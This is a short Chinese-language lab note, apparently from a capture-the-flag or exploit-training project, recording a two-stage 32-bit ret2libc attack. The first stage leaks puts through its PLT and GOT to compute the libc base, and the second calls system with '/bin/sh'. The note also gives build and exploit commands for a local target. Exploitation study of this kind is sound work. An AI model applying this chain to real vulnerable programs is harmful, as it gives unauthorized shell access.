# ret2libc3 验证记录

## 阶段一

```text
padding + puts PLT + _start + puts GOT
```

接收 `puts` 运行时地址，计算：

```text
libc_base = leaked_puts - libc.symbols["puts"]
```

## 阶段二

```text
padding + system + 占位返回地址 + /bin/sh
```

## 已验证

- Python 语法和 CLI 通过。
- 需要正式 32 位 ELF 和靶机匹配 libc 才能动态验证。
- 当前宿主机缺少 multilib，未生成正式目标。

## 正式复现

```bash
make -C src/ret2libc3 clean all
.venv/bin/python src/ret2libc3/exploit.py src/ret2libc3/target --libc /path/to/libc.so.6
```